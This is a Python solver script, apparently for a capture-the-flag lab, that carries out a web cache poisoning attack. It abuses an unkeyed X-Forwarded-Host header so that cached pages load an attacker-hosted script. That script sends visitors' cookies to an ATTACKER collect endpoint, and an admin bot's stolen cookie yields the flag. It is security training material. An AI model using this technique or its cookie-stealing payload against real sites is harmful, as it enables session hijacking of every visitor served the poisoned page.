"""33 Web cache poisoning: X-Forwarded-Host is reflected into a <script src> but is not part
of the cache key. Poison the cached page so every visitor loads our script."""
import requests
from common import BASE, ATTACKER, step, show, host_page, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
requests.post(f"{BASE}/cache/clear")
URL = f"{BASE}/cache/home?lang=en"

step("Look for cache headers and reflected request headers")
r = requests.get(URL)
show("X-Cache", r.headers.get("X-Cache"))
show("body", r.text)
r = requests.get(URL)
show("X-Cache (again)", r.headers.get("X-Cache"))

step("Cache-buster param so tests don't poison real users, then probe X-Forwarded-Host")
r = requests.get(f"{BASE}/cache/home?cb=probe1", headers={"X-Forwarded-Host": "zq1.example"})
show("reflected", r.text)
r = requests.get(f"{BASE}/cache/home?cb=probe1")
show("plain request, same key", f"{r.headers.get('X-Cache')} {r.text[:90]}")
step("Header is unkeyed: a plain request gets the poisoned copy")

js = f"fetch('{ATTACKER}/collect?c='+encodeURIComponent(document.cookie))"
step("The app appends /static/analytics.js to our host, so host the script at that path")
show("hosted at", host_page("static/analytics.js", js))
step("Poison only lands on a MISS. Re-send until the cached copy expires (TTL ~10 s)")
import time
for attempt in range(30):
    r = requests.get(URL, headers={"X-Forwarded-Host": "localhost:5001/page"})
    print(f"    attempt {attempt + 1}: X-Cache={r.headers.get('X-Cache')}")
    if r.headers.get("X-Cache") == "MISS":
        break
    time.sleep(1)
show("poisoned entry", r.text[:110])

step("Victim (admin bot) visits the normal URL")
show("bot", admin_bot("33", URL))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
